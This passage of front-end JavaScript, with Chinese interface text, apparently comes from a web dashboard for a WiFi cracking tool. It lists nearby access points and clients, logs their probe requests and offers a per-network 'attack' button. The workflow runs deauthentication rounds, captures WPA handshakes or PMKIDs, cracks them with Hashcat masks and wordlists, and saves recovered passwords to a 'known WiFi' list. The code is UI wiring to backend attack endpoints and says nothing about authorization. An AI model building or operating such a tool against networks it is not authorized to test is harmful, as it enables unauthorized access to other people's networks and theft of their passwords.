  groups.forEach((g, i) => {
    const tone = rssiTone(g.best_rssi);
    svg += '<ellipse cx="' + g.cx + '" cy="' + g.cy + '" rx="' + g.rx + '" ry="' + g.ry
      + '" fill="' + rssiBg(g.best_rssi) + '" stroke="' + tone + '" stroke-opacity="0.85" stroke-width="1.5"'
      + ' style="cursor:pointer" onclick="openOverviewAP(' + i + ')"/>';
  });

  // 未归属设备不是肚子，只是底部竖向平铺的客户端；肚子只代表 AP/热点
  svg += edges;

  groups.forEach(g => {
    const label = g.label.length > 26 ? g.label.slice(0, 25) + '…' : g.label;
    const typeLabel = (g.apTypeLabel || '未知 AP');
    const typeShort = typeLabel.length > 22 ? typeLabel.slice(0, 21) + '…' : typeLabel;
    const channels = g.channels.length ? 'CH ' + g.channels.join('/') : 'CH ?';
    svg += '<text x="' + g.cx + '" y="' + (g.cy - g.ry + 16) + '" text-anchor="middle" font-size="12.5" font-weight="700" fill="#e2e8f0">' + esc(label) + '</text>';
    svg += '<text x="' + g.cx + '" y="' + (g.cy - g.ry + 31) + '" text-anchor="middle" font-size="9.5" fill="#fbbf24">' + esc(typeShort) + '</text>';
    svg += '<text x="' + g.cx + '" y="' + (g.cy - g.ry + 45) + '" text-anchor="middle" font-size="9" fill="#94a3b8">'
      + g.bssids.size + ' BSSID · ' + esc(channels) + '</text>';
    svg += '<text x="' + g.cx + '" y="' + (g.cy + g.ry - 9) + '" text-anchor="middle" font-size="9.5" fill="#cbd5e1">'
      + 'A ' + g.a + ' · B ' + g.b + ' · C ' + g.c + '</text>';
  });

  svg += '<rect x="34" y="' + (bottomTop + 18) + '" width="' + (W - 68) + '" height="' + (H - bottomTop - 32)
    + '" rx="14" fill="rgba(107,114,128,0.055)" stroke="rgba(107,114,128,0.45)" stroke-dasharray="5 5"/>';
  svg += '<text x="54" y="' + (bottomTop + 42) + '" font-size="11" fill="#9ca3af">未归属设备（竖向平铺，不放进肚子里）；右侧 = 未发现 AP 的 Probe 目标</text>';
  svg += '<text x="54" y="' + (bottomTop + 58) + '" font-size="10" fill="#6b7280">只有热点/AP 才是肚子；客户端只作为独立节点出现 · D 仅监测 ' + data.dCount + ' 台</text>';
  if (targets.length) {
    svg += '<text x="' + (W - 300) + '" y="' + (bottomTop + 42) + '" font-size="11" fill="#facc15">Probe 目标（未发现 AP）</text>';
  }
  svg += '<text x="' + outerX + '" y="' + (outerStartY - 12) + '" text-anchor="middle" font-size="10" fill="#9ca3af">未归属客户端</text>';

  data.devices.forEach(d => {
    const p = pos.get(d.mac);
    if (!p) return;
    svg += overviewNodeSvg(d, p);
  });

  targets.forEach(t => {
    const label = t.ssid.length > 24 ? t.ssid.slice(0, 23) + '…' : t.ssid;
    svg += '<rect x="' + (t.cx - 100) + '" y="' + (t.cy - 13) + '" width="200" height="26" rx="13" fill="rgba(234,179,8,0.10)" stroke="#eab308" stroke-opacity="0.7" stroke-dasharray="3 3"/>';
    svg += '<text x="' + t.cx + '" y="' + (t.cy + 4) + '" text-anchor="middle" font-size="9.5" fill="#facc15">? ' + esc(label) + '</text>';
  });
  svg += '</svg>';

  box.innerHTML = '<div class="detail-note warn" style="margin-bottom:10px;">每个热点名 = 一个肚子（肚子只代表 AP/热点）；肚子里只放 A 当前关联。B−A 历史用蓝色虚线、C Probe 用黄色点线挂在外面；未归属客户端在底部竖向平铺，不再放进肚子里。点肚子看热点详情，点设备看设备档案。一个设备只出现一次。</div>'
    + '<div style="overflow:auto;border:1px solid var(--border);border-radius:12px;background:#0b1220;">' + svg + '</div>'
    + '<div style="display:flex;gap:16px;flex-wrap:wrap;margin-top:10px;font-size:11px;color:var(--text3);">'
    + '<span><b style="color:#22c55e;">●</b> 当前连接，在肚子里</span>'
    + '<span><b style="color:#3b82f6;">┄</b> 曾经关联，当前未连此 AP</span>'
    + '<span><b style="color:#eab308;">┅→</b> 客户端 Probe 该 SSID</span>'
    + '<span><b style="color:#6b7280;">◌</b> D 仅监测，无关系线</span>'
    + '</div>';
}

function openOverviewAP(index) {
  const g = (globalThis._overviewGroups || [])[index];
  if (!g) return;
  const m = document.getElementById('device-modal');
  const body = document.getElementById('device-modal-body');
  const sub = document.getElementById('device-modal-sub');
  if (!m || !body) return;
  const title = m.querySelector('.modal-title');
  if (title) title.textContent = '热点详情 · ' + g.label;
  if (sub) sub.textContent = '同一个 SSID 的不同 BSSID（不同射频/AP），下面是每个 BSSID 的热点为中心 Venn；这不是两次扫描结果';
  const latestSeen = g.aps.map(a => String(a.last_seen || '')).filter(Boolean).sort().pop() || '';
  let html = '<div class="detail-note warn" style="margin-bottom:10px;">热点名：<b>' + esc(g.label)
    + '</b> · 类型：<b>' + esc(g.apTypeLabel || '未知 AP') + '</b> · ' + g.bssids.size + ' 个 BSSID · A 当前 ' + g.a + ' / B 曾关联 ' + g.b + ' / C Probe ' + g.c + '</div>'
    + '<div class="detail-note" style="margin-bottom:10px;">同一个 SSID 可能同时有 2.4G 和 5G 两个 BSSID（或两台 AP）。客户端关联是按 BSSID 统计的，所以会出现一个 BSSID 有客户端、另一个为 0；不是两次扫描。最近一次出现：<b>' + esc(latestSeen || '—') + '</b>。</div>';
  g.aps.forEach(ap => {
    const r = apRelationSets(ap);
    const clients = Object.keys(ap.clients || {}).sort();
    const isLatest = latestSeen && String(ap.last_seen || '') === latestSeen;
    const latestBadge = isLatest
      ? '<span class="badge" style="background:rgba(34,197,94,0.18);color:#4ade80;font-size:10px;">最新</span>'
      : '';
    html += '<div class="detail-section"><h4>'
      + esc(ap.essid || '(隐藏 SSID)') + ' <span style="font-family:var(--font-code);font-weight:400;color:var(--accent);">' + esc(ap.bssid) + '</span> '
      + getBandBadge(ap.channel) + ' ' + latestBadge + ' ' + deviceTypeBadge(ap)
      + ' <span class="badge" style="background:rgba(59,130,246,0.15);color:#60a5fa;font-size:10px;">客户端 ' + clients.length + '</span>'
      + '</h4>';
    html += '<div class="detail-kv">'
      + '<span>厂商 <b>' + esc(ap.vendor || '未知') + '</b></span>'
      + '<span>频道 <b>' + esc(ap.channel || '?') + '</b></span>'
      + '<span>加密 <b>' + esc(ap.auth_mode || '—') + '</b></span>'
      + '<span>最佳 <b>' + (ap.best_rssi === null || ap.best_rssi === undefined ? '—' : ap.best_rssi) + ' dBm</b></span>'
      + '<span>首次 <b>' + esc(ap.first_seen || '—') + '</b></span>'
      + '<span>最近 <b>' + esc(ap.last_seen || '—') + '</b></span>'
      + '</div>';
    html += apTopologySvg(ap, r);
    if (clients.length) {
      let rows = '';
      clients.forEach(mac => {
        const c = ap.clients[mac] || {};
        const pwr = c.last_rssi !== null && c.last_rssi !== undefined ? c.last_rssi : c.power;
        rows += '<tr><td><button class="link-btn" onclick="openDeviceDetail(\'' + esc(mac) + '\')">' + esc(mac) + '</button></td>'
          + '<td>' + deviceTypeBadge(c) + '</td>'
          + '<td>' + esc(c.vendor || '未知') + '</td>'
          + '<td>' + (pwr === null || pwr === undefined ? '—' : pwr) + ' dBm</td>'
          + '<td style="font-family:var(--font-code);font-size:10px;">' + (c.packets || 0) + '</td></tr>';
      });
      html += '<div style="margin-top:10px;font-size:12px;color:var(--text2);">当前关联客户端 (' + clients.length + ')</div>'
        + '<div style="overflow-x:auto;"><table style="min-width:620px;"><thead><tr><th>MAC</th><th>类型</th><th>厂商</th><th>信号</th><th>包数</th></tr></thead><tbody>' + rows + '</tbody></table></div>';
    } else {
      html += '<div class="detail-note" style="margin-top:10px;">这个 BSSID 当前没有关联客户端。</div>';
    }
    html += '</div>';
  });
  body.innerHTML = html;
  m.classList.add('open');
}

function renderTopology() {
  const apBtn = document.getElementById('topo-mode-ap');
  const devBtn = document.getElementById('topo-mode-device');
  apBtn.className = 'btn btn-sm ' + (topoMode === 'ap' ? 'btn-primary' : 'btn-ghost');
  devBtn.className = 'btn btn-sm ' + (topoMode === 'device' ? 'btn-primary' : 'btn-ghost');
  if (topoMode === 'ap') {
    renderAPTopology();
    return;
  }
  const devices = buildDevices(libItems);
  const multi = devices.filter(d => d.aps.length > 1).length;
  document.getElementById('lib-status').textContent = '设备 ' + devices.length + ' 台 · 跨 2 个及以上热点 ' + multi + ' 台';
  const box = document.getElementById('lib-list');
  if (!devices.length) {
    box.innerHTML = '<div class="empty-state"><div class="icon">🧭</div><div>还没有客户端记录，先扫描并等待设备发帧</div></div>';
    return;
  }
  devices.sort((a, b) => (b.aps.length - a.aps.length) || (b.last_seen > a.last_seen ? 1 : -1));
  let html = '';
  devices.forEach(d => {
    const n = d.aps.length;
    html += '<div style="background:var(--bg2);border:1px solid var(--border);border-radius:10px;padding:14px;margin-bottom:10px;">'
      + '<div style="display:flex;gap:10px;flex-wrap:wrap;align-items:center;">'
      + '<span style="font-family:var(--font-code);font-size:13px;color:var(--accent);">' + esc(d.mac) + '</span>'
      + '<span class="badge ' + (n > 1 ? 'badge-green' : 'badge-blue') + '">跨 ' + n + ' 个热点</span>'
      + (d.best_rssi !== undefined ? '<span class="badge" style="background:' + rssiBg(d.best_rssi) + ';color:' + rssiTone(d.best_rssi) + ';">最强 ' + d.best_rssi + ' dBm</span>' : '')
      + (d.vendor ? '<span style="font-size:11px;color:var(--text2);">' + esc(d.vendor) + '</span>' : '')
      + '</div>'
      + '<div style="margin-top:6px;font-size:11px;color:var(--text3);">首次 ' + esc(d.first_seen || '—')
      + ' · 最近 ' + esc(d.last_seen || '—') + ' · 记录 ' + d.seen + ' 次</div>'
      + deviceTopologySvg(d)
      + (n > 8 ? '<div style="margin-top:4px;font-size:11px;color:var(--text3);">另有 ' + (n - 8) + ' 个热点未显示</div>' : '')
      + '</div>';
  });
  box.innerHTML = html;
}

function exportLibrary() { window.location = '/api/library/export'; }

async function importLibrary(input) {
  const f = input.files[0];
  if (!f) return;
  const fd = new FormData();
  fd.append('file', f);
  const r = await fetch('/api/library/import', {method: 'POST', body: fd});
  const d = await r.json();
  document.getElementById('lib-status').textContent = d.ok ? ('导入成功，库内共 ' + d.aps + ' 个 BSSID') : ('导入失败：' + (d.error || ''));
  input.value = '';
  loadLibrary();
}

function setSort(field) {
  if (sortField === field) {
    sortDir = sortDir === 'desc' ? 'asc' : 'desc';
  } else {
    sortField = field;
    sortDir = 'desc';
  }
  // 重新渲染当前列表
  fetch('/api/scan/status').then(r => r.json()).then(data => {
    if (data.aps && data.aps.length) renderAPs(data.aps);
  });
}

function sortArrow(field) {
  if (sortField !== field) return '';
  return sortDir === 'desc' ? '↓' : '↑';
}

function getBandBadge(channel) {
  const ch = parseInt(channel) || 0;
  if (ch >= 1 && ch <= 14) return '<span class="badge" style="background:rgba(59,130,246,0.15);color:#60a5fa;font-size:10px;padding:1px 6px;">2.4G</span>';
  if (ch >= 36) return '<span class="badge" style="background:rgba(168,85,247,0.15);color:#c084fc;font-size:10px;padding:1px 6px;">5G</span>';
  return '';
}

function signalBars(power) {
  const color = rssiTone(power);
  const level = Number(power) >= -55 ? 4 : Number(power) >= -70 ? 3 : Number(power) >= -85 ? 2 : 1;
  let html = '<div class="signal-bar">';
  for (let i = 1; i <= 4; i++) {
    html += `<span style="height:${i*4}px;background:${i <= level ? color : 'var(--border)'}"></span>`;
  }
  html += '</div>';
  return html;
}

function renderUnassociated(stations) {
  const list = [...(stations || [])].sort((a, b) => {
    const av = Number(a.power !== undefined ? a.power : a.last_rssi) || -999;
    const bv = Number(b.power !== undefined ? b.power : b.last_rssi) || -999;
    return bv - av;
  });
  const countEl = document.getElementById('unassoc-count');
  if (countEl) countEl.textContent = list.length + ' 台';
  const box = document.getElementById('unassoc-list');
  if (!box) return;
  if (!list.length) {
    box.innerHTML = '<div class="empty-state" style="padding:24px;"><div>本次扫描还没有捕获到未关联设备</div></div>';
    return;
  }
  let rows = '';
  list.forEach(s => {
    let probed = s.probed_essids;
    if (Array.isArray(probed)) probed = probed.join(', ');
    probed = probed || '—';
    const pwr = s.power !== undefined ? s.power : s.last_rssi;
    const rand = s.is_random ? ' <span class="badge badge-yellow" style="font-size:9px;">随机MAC</span>' : '';
    rows += '<tr>'
      + '<td style="font-family:var(--font-code);font-size:11px;white-space:nowrap;"><button class="link-btn" onclick="openDeviceDetail(\'' + esc(s.mac) + '\')">' + esc(s.mac) + '</button>' + rand + '</td>'
      + '<td>' + deviceTypeBadge(s) + '</td>'
      + '<td style="font-size:11px;color:var(--text2);">' + esc(s.vendor || '未知') + '</td>'
      + '<td><span class="badge" style="background:' + rssiBg(pwr) + ';color:' + rssiTone(pwr) + ';font-size:10px;">' + (pwr === null || pwr === undefined ? '—' : pwr) + ' dBm</span></td>'
      + '<td style="font-size:11px;font-family:var(--font-code);">' + (s.packets || 0) + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(s.sta_first_seen || '—') + '</td>'
      + '<td style="font-size:10px;color:var(--text3);white-space:nowrap;">' + esc(s.sta_last_seen || '—') + '</td>'
      + '<td style="font-size:10px;color:#fbbf24;max-width:260px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;" title="' + esc(probed) + '">' + esc(probed) + '</td>'
      + '<td><button class="btn btn-sm btn-ghost" onclick="openDeviceDetail(\'' + esc(s.mac) + '\')">档案</button></td>'
      + '</tr>';
  });
  box.innerHTML = '<div style="overflow-x:auto;"><table style="min-width:980px;"><thead><tr>'
    + '<th>设备 MAC</th><th>类型（推断）</th><th>厂商</th><th>信号</th><th>包数</th><th>首次</th><th>最近</th><th>Probe 历史（非当前连接）</th><th>档案</th>'
    + '</tr></thead><tbody>' + rows + '</tbody></table></div>';
}

function renderAPs(aps) {
  if (!aps.length) {
    document.getElementById('ap-list').innerHTML = '<div class="empty-state"><div class="icon">📡</div><div>未发现 AP</div></div>';
    return;
  }
  let html = '<table><thead><tr>'
    + '<th style="cursor:pointer" onclick="setSort(\'power\')">信号 ' + sortArrow('power') + '</th>'
    + '<th style="cursor:pointer" onclick="setSort(\'essid\')">ESSID ' + sortArrow('essid') + '</th>'
    + '<th>BSSID</th>'
    + '<th style="cursor:pointer" onclick="setSort(\'channel\')">频道 ' + sortArrow('channel') + '</th>'
    + '<th>加密</th>'
    + '<th>WPS</th>'
    + '<th style="cursor:pointer" onclick="setSort(\'client_count\')">用户 ' + sortArrow('client_count') + '</th>'
    + '<th>操作</th></tr></thead><tbody>';
  const sorted = [...aps].sort((a, b) => {
    let va = a[sortField], vb = b[sortField];
    if (typeof va === 'string') { va = (va||'').toLowerCase(); vb = (vb||'').toLowerCase(); }
    if (sortDir === 'asc') return va > vb ? 1 : -1;
    return va < vb ? 1 : -1;
  });
  sorted.forEach((ap, idx) => {
    const enc = ap.privacy || '';
    let badge = '<span class="badge badge-blue">' + enc + '</span>';
    if (enc.includes('WPA3')) badge = '<span class="badge badge-purple">WPA3</span>';
    else if (enc.includes('WPA2') && enc.includes('WPA')) badge = '<span class="badge badge-green">WPA2</span>';
    else if (enc.includes('WPA2')) badge = '<span class="badge badge-green">WPA2</span>';
    else if (enc.includes('WPA')) badge = '<span class="badge badge-yellow">WPA1</span>';
    else if (enc.includes('WEP')) badge = '<span class="badge badge-red">WEP</span>';
    else if (enc === 'OPN' || enc === '' || enc === 'OPEN') badge = '<span class="badge" style="background:var(--bg3);color:var(--text2)">开放</span>';
    let wpsBadge = '<span class="badge" style="background:var(--bg3);color:var(--text2)">未知</span>';
    if (ap.wps === true) {
      const wv = ap.wps_version ? ' v' + ap.wps_version : '';
      const wl = ap.wps_locked ? ' (锁)' : '';
      wpsBadge = '<span class="badge badge-purple" title="' + escapeHtml(ap.wps_device || '') + '">WPS' + wv + wl + '</span>';
    } else if (ap.wps === false) {
      wpsBadge = '<span class="badge" style="background:var(--bg3);color:var(--text2)">无</span>';
    }
    const cc = ap.client_count || 0;
    const userBadge = cc > 0
      ? '<span class="badge badge-green" style="cursor:pointer" title="点击查看客户端">' + cc + '</span>'
      : '<span class="badge" style="background:var(--bg2);color:var(--text3)">0</span>';
    const rowId = 'ap-row-' + idx;
    const detailId = 'ap-detail-' + idx;
    html += '<tr id="' + rowId + '" style="cursor:pointer" onclick="toggleAPDetail(' + idx + ')">'
      + '<td>' + signalBars(ap.power) + ' <span style="color:' + rssiTone(ap.power) + ';font-size:11px;font-weight:600">' + ap.power + ' dBm</span></td>'
      + '<td style="font-weight:500">' + escapeHtml(ap.essid) + ' ' + getBandBadge(ap.channel) + '</td>'
      + '<td style="font-family:var(--font-code);font-size:12px;color:var(--text2)">' + ap.bssid + '</td>'
      + '<td>' + ap.channel + '</td>'
      + '<td>' + badge + '</td>'
      + '<td>' + wpsBadge + '</td>'
      + '<td>' + userBadge + '</td>'
      + '<td onclick="event.stopPropagation()"><button class="btn btn-sm btn-primary" onclick="selectTarget(\'' + ap.bssid + '\',' + ap.channel + ',\'' + escapeHtml(ap.essid).replace(/'/g, "\\'") + '\')">攻击</button></td>'
      + '</tr>';
    // 展开详情行
    html += '<tr id="' + detailId + '" style="display:none"><td colspan="8" style="padding:0;border:none;background:var(--bg2)">';
    if (cc > 0 && ap.clients) {
      html += '<div style="padding:12px 16px;border-left:3px solid var(--accent)">';
      html += '<div style="font-size:12px;color:var(--text2);margin-bottom:8px;font-weight:500">关联客户端 (' + cc + ')</div>';
      html += clientDetailTable(ap.clients);
    } else {
      html += '<div style="padding:12px 16px;color:var(--text3);font-size:12px">暂无关联客户端（可能是新 AP 或客户端处于休眠）</div>';
    }
    html += '</td></tr>';
  });
  html += '</tbody></table>';
  const prevScroll = window.scrollY;
  document.getElementById('ap-list').innerHTML = html;
  lastSortedBssids = sorted.map(a => a.bssid);
  // 轮询刷新会重建表格，这里恢复之前展开的客户端详情，避免点开就跳走
  if (openDetailBssid) {
    const i = lastSortedBssids.indexOf(openDetailBssid);
    const el = i >= 0 ? document.getElementById('ap-detail-' + i) : null;
    if (el) el.style.display = '';
    else openDetailBssid = null;
  }
  window.scrollTo(0, prevScroll);
}

function toggleAPDetail(idx) {
  const el = document.getElementById('ap-detail-' + idx);
  if (!el) return;
  const bssid = lastSortedBssids[idx] || '';
  const opening = el.style.display === 'none';
  el.style.display = opening ? '' : 'none';
  if (opening) openDetailBssid = bssid;
  else if (openDetailBssid === bssid) openDetailBssid = null;
}

function escapeHtml(s) {
  const d = document.createElement('div');
  d.textContent = s;
  return d.innerHTML;
}

// 页面加载时获取历史扫描记录（直接调用，script 在页面底部，DOM 已就绪）
loadScanHistory();

async function resumeScanIfRunning() {
  try {
    const d = await (await fetch('/api/scan/status', {cache: 'no-store'})).json();
    if (d.status !== 'scanning') return;
    isScanning = true;
    scanContinuous = !!d.continuous;
    const btn = document.getElementById('scan-btn');
    btn.textContent = '停止扫描';
    btn.className = 'btn btn-danger';
    const cont = document.getElementById('scan-cont-btn');
    if (cont) cont.disabled = true;
    document.getElementById('scan-status').className = 'status-box status-running';
    document.getElementById('scan-status').innerHTML = '<span class="spinner"></span> 扫描 #' + (d.scan_id || '') + ' 仍在运行，已恢复轮询；每 15 秒自动保存';
    if (scanPoller) clearInterval(scanPoller);
    scanPoller = setInterval(pollScan, 1000);
    pollScan();
  } catch (e) {}
}
resumeScanIfRunning();

function selectTarget(bssid, channel, essid) {
  currentTarget = {bssid, channel, essid};
  document.getElementById('attack-target').innerHTML =
    `<span style="color:var(--text);font-weight:500">${escapeHtml(essid)}</span>
     <span style="color:var(--text2);font-family:var(--font-code);font-size:12px;margin-left:12px">${bssid}</span>
     <span class="badge badge-blue" style="margin-left:12px">CH ${channel}</span>`;
  document.getElementById('attack-btn').disabled = false;
  switchTab('attack');
  document.querySelectorAll('.tab')[1].classList.add('active');
  document.querySelectorAll('.tab')[0].classList.remove('active');
}

// ---- 攻击 ----
function onAttackModeChange() {
  const mode = document.getElementById('attack-mode').value;
  const dictMode = mode === 'dict' || mode === 'hybrid6' || mode === 'hybrid7';
  document.getElementById('dict-group').style.display = dictMode ? '' : 'none';
  document.getElementById('mask-group').style.display = (mode === 'dict') ? 'none' : '';
  if (dictMode && !document.getElementById('attack-dict').options.length) loadWordlists();
}

function applyAttackMaskPreset() {
  const sel = document.getElementById('attack-mask-preset');
  if (sel.value) document.getElementById('attack-mask').value = sel.value;
}

function collectAttackParams() {
  const mode = document.getElementById('attack-mode').value;
  return {
    mode: mode,
    mask: document.getElementById('attack-mask').value,
    charset: document.getElementById('attack-charset').value,
    dictionary: document.getElementById('attack-dict').value || '',
    workload: parseInt(document.getElementById('attack-workload').value) || 2,
    device: parseInt(document.getElementById('attack-device').value) || 2,
    force: document.getElementById('attack-force').checked,
    hash_mode: document.getElementById('attack-hashmode').value || '22000'
  };
}

async function loadWordlists() {
  const sel = document.getElementById('attack-dict');
  const cur = sel.value;
  sel.innerHTML = '<option value="">加载中...</option>';
  try {
    const r = await fetch('/api/wordlists');
    const data = await r.json();
    if (!data.ok) {
      sel.innerHTML = '<option value="">' + escapeHtml(data.error || '无法读取字典目录') + '</option>';
      return;
    }
    if (!data.files.length) {
      sel.innerHTML = '<option value="">wordlists 目录为空</option>';
      return;
    }
    sel.innerHTML = data.files.map(f =>
      `<option value="${escapeHtml(f.name)}">${escapeHtml(f.name)}（${(f.size/1048576).toFixed(1)} MB）</option>`).join('');
    if (cur) sel.value = cur;
  } catch (e) {
    sel.innerHTML = '<option value="">加载失败</option>';
  }
}

async function filterWordlist() {
  const name = document.getElementById('attack-dict').value;
  const info = document.getElementById('dict-filter-info');
  if (!name) { info.textContent = '先选择字典文件'; return; }
  const len = parseInt(document.getElementById('dict-len').value) || 8;
  const cs = document.getElementById('dict-charset').value;
  info.textContent = '预切分中...（大字典需要几十秒）';
  try {
    const r = await fetch('/api/wordlists/filter', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({name: name, length: len, charset: cs})
    });
    const data = await r.json();
    if (!data.ok) { info.textContent = '失败：' + (data.error || ''); return; }
    info.textContent = '已生成 ' + (data.count != null ? data.count + ' 条' : '过滤副本') + '，已自动切换';
    await loadWordlists();
    const base = data.path.split('/').pop();
    document.getElementById('attack-dict').value = base;
  } catch (e) {
    info.textContent = '失败：' + e;
  }
}

async function startAttack() {
  if (!currentTarget) return;
  const btn = document.getElementById('attack-btn');
  btn.disabled = true;
  btn.innerHTML = '<span class="spinner"></span> 攻击中...';
  document.getElementById('attack-result').innerHTML = '';
  document.getElementById('attack-log').innerHTML = '';
  document.getElementById('attack-progress').style.display = 'none';
  document.getElementById('attack-progress-fill').style.width = '0%';

  await fetch('/api/attack/start', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(Object.assign({}, currentTarget, collectAttackParams()))
  });

  if (attackPoller) clearInterval(attackPoller);
  attackPoller = setInterval(pollAttack, 1500);
}

const STATUS_MAP = {
  'idle': ['status-idle', '等待开始'],
  'starting': ['status-running', '初始化...'],
  'scanning_clients': ['status-running', '扫描目标频道，寻找客户端...'],
  'capturing': ['status-running', '抓包中...'],
  'converting': ['status-running', '转换哈希格式...'],
  'uploading': ['status-running', '上传哈希到 Windows...'],
  'cracking': ['status-running', 'Hashcat 破解中...'],
  'success': ['status-success', '破解成功！'],
  'failed': ['status-failed', '攻击失败'],
  'exhausted': ['status-failed', '掩码未命中'],
  'error': ['status-failed', '发生错误'],
};

async function pollAttack() {
  const r = await fetch('/api/attack/status');
  const data = await r.json();

  // 状态
  let [cls, text] = STATUS_MAP[data.status] || ['status-running', data.status];
  if (data.status.startsWith('deauth_round_')) {
    cls = 'status-running';
    text = 'Deauth 攻击中（第 ' + data.status.split('_')[2] + ' 轮）...';
  }
  const sb = document.getElementById('attack-status');
  sb.className = 'status-box ' + cls;
  sb.innerHTML = (cls.includes('running') ? '<span class="spinner"></span> ' : '') + text;

  // 日志
  const logBox = document.getElementById('attack-log');
  if (data.log && data.log.length) {
    logBox.innerHTML = data.log.map(l =>
      `<div><span class="log-time">${l.substring(0,10)}</span> ${escapeHtml(l.substring(11))}</div>`
    ).join('');
    logBox.scrollTop = logBox.scrollHeight;
  }

  // 实时进度（Hashcat）
  const prog = data.progress;
  if (data.status === 'cracking') {
    document.getElementById('attack-progress').style.display = '';
    if (prog) {
      document.getElementById('attack-progress-fill').style.width = (prog.percent || 0) + '%';
      document.getElementById('attack-progress-text').textContent =
        '进度 ' + (prog.percent || 0).toFixed(2) + '%（' + prog.done + '/' + prog.total + '）'
        + (data.speed ? ' · ' + data.speed : '')
        + (data.recovered ? ' · ' + data.recovered : '');
    }
  } else if (['success', 'failed', 'exhausted', 'error'].includes(data.status)) {
    document.getElementById('attack-progress').style.display = 'none';
  }

  // 结束状态
  if (['success', 'failed', 'exhausted', 'error'].includes(data.status)) {
    clearInterval(attackPoller);
    const btn = document.getElementById('attack-btn');
    btn.disabled = false;
    btn.textContent = '重新攻击';

    if (data.status === 'success' && data.result) {
      document.getElementById('attack-result').innerHTML = `
        <div class="result-card">
          <div class="ssid">${escapeHtml(data.result.essid)}</div>
          <div style="color:var(--text2);font-size:13px;font-family:var(--font-code)">${data.result.bssid}</div>
          <div class="password">${escapeHtml(data.result.password)}</div>
          <div class="meta">已保存到「已知 WiFi」列表</div>
        </div>`;
    } else if (data.result && (data.result.error || data.result.reasons)) {
      const r = data.result;
      const d = r.diagnosis || null;
      const reasons = (r.reasons && r.reasons.length) ? r.reasons : [r.error];
      const missing = r.missing || [];
      const advice = r.advice || [];
      const rows = d ? [
        ['抓包帧数', d.packets],
        ['EAPOL 总帧', d.eapol_total],
        ['AP→客户端 (M1/M3)', d.eapol_from_ap],
        ['客户端→AP (M2/M4)', d.eapol_from_sta],
        ['关联客户端', d.station_count],
        ['PMKID', d.pmkid],
        ['可用 hc22000 哈希', d.hash_total],
      ] : [];
      const li = (x) => `<div style="color:var(--text2);font-size:13px;line-height:1.7">· ${escapeHtml(String(x))}</div>`;
      document.getElementById('attack-result').innerHTML = `
        <div class="card" style="border-color:var(--red)">
          <div style="color:var(--red);font-weight:500;margin-bottom:8px">失败原因</div>
          ${reasons.map(li).join('')}
          ${rows.length ? `
            <div style="color:var(--text);font-weight:500;margin:14px 0 6px">抓包诊断</div>
            <table style="width:100%;font-size:13px;border-collapse:collapse">
              ${rows.map(([k,v]) => `<tr><td style="color:var(--text2);padding:3px 0">${k}</td><td style="text-align:right;font-family:var(--font-code)">${v}</td></tr>`).join('')}
            </table>` : ''}
          ${missing.length ? `
            <div style="color:var(--text);font-weight:500;margin:14px 0 6px">EAPOL 还缺什么</div>
            ${missing.map(li).join('')}` : ''}
          ${advice.length ? `
            <div style="color:var(--text);font-weight:500;margin:14px 0 6px">下一步</div>
            ${advice.map(li).join('')}` : ''}
        </div>`;
    }
  }
}

// ---- 已知 WiFi ----
async function loadKnown() {
  const r = await fetch('/api/known');
  const data = await r.json();
  const list = document.getElementById('known-list');
  if (!data.length) {
    list.innerHTML = '<div class="empty-state" style="grid-column:1/-1"><div class="icon">🔓</div><div>暂无已破解的 WiFi</div></div>';
    return;
  }
  list.innerHTML = data.map(k => `
    <div class="known-card">
      <button class="k-del" onclick="deleteKnown('${k.bssid}')">×</button>
      <div class="k-ssid">${escapeHtml(k.essid)}</div>
      <div class="k-bssid">${k.bssid} · CH ${k.channel}</div>
      <div class="k-password">${escapeHtml(k.password)}</div>
      <div class="k-meta">破解于 ${k.cracked_at}${k.client ? ' · 客户端 ' + k.client : ''}</div>
    </div>
  `).join('');
}

async function deleteKnown(bssid) {
  if (!confirm('确认删除这条记录？')) return;
  await fetch('/api/known/' + bssid, {method: 'DELETE'});
  loadKnown();
}

// ---- 资产管理 ----
async function loadAssets() {
  const r = await fetch('/api/assets');
  const files = await r.json();
  const list = document.getElementById('assets-list');
  if (!files.length) {
    list.innerHTML = '<div class="empty-state"><div class="icon">📁</div><div>暂无资产文件，攻击成功后自动归档</div></div>';
    return;
  }
  let html = '<table><thead><tr><th>文件名</th><th>类型</th><th>大小</th><th>归档时间</th><th>操作</th></tr></thead><tbody>';
  files.forEach(f => {
    const badge = f.type === '哈希文件'
      ? '<span class="badge badge-green">哈希</span>'
      : '<span class="badge badge-blue">抓包</span>';
    html += '<tr>'
      + '<td style="font-family:var(--font-code);font-size:12px;">' + escapeHtml(f.name) + '</td>'
      + '<td>' + badge + '</td>'
      + '<td>' + f.size_human + '</td>'
      + '<td style="color:var(--text2);font-size:12px;">' + f.modified + '</td>'
      + '<td style="white-space:nowrap;">'
      + (f.type === '哈希文件' ? '<button class="btn btn-sm btn-primary" onclick="crackAsset(\'' + f.name + '\')" style="margin-right:8px;">破解</button>' : '')
      + '<a href="/api/assets/' + encodeURIComponent(f.name) + '" download="' + f.name + '" class="btn btn-sm btn-ghost" style="text-decoration:none;margin-right:8px;">下载</a>'
      + '<button class="btn btn-sm btn-ghost" onclick="deleteAsset(\'' + f.name + '\')">删除</button>'
      + '</td></tr>';
  });
  html += '</tbody></table>';
  list.innerHTML = html;
}

async function deleteAsset(filename) {
  if (!confirm('确认删除 ' + filename + ' ?')) return;
  await fetch('/api/assets/' + encodeURIComponent(filename), {method: 'DELETE'});
  loadAssets();
}

async function crackAsset(filename) {
  if (!confirm('使用资产文件 ' + filename + ' 直接发起破解？')) return;
  await fetch('/api/attack/from_asset', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(Object.assign({filename: filename}, collectAttackParams()))
  });
  // 跳转到攻击页面
  document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
  document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
  document.querySelectorAll('.tab')[2].classList.add('active');
  document.getElementById('panel-attack').classList.add('active');
  document.getElementById('attack-target').innerHTML = '<span style="color:var(--text);font-weight:500;">从资产文件破解</span><span style="color:var(--text2);font-family:var(--font-code);font-size:12px;margin-left:12px;">' + filename + '</span>';
  document.getElementById('attack-btn').disabled = true;
  document.getElementById('attack-result').innerHTML = '';
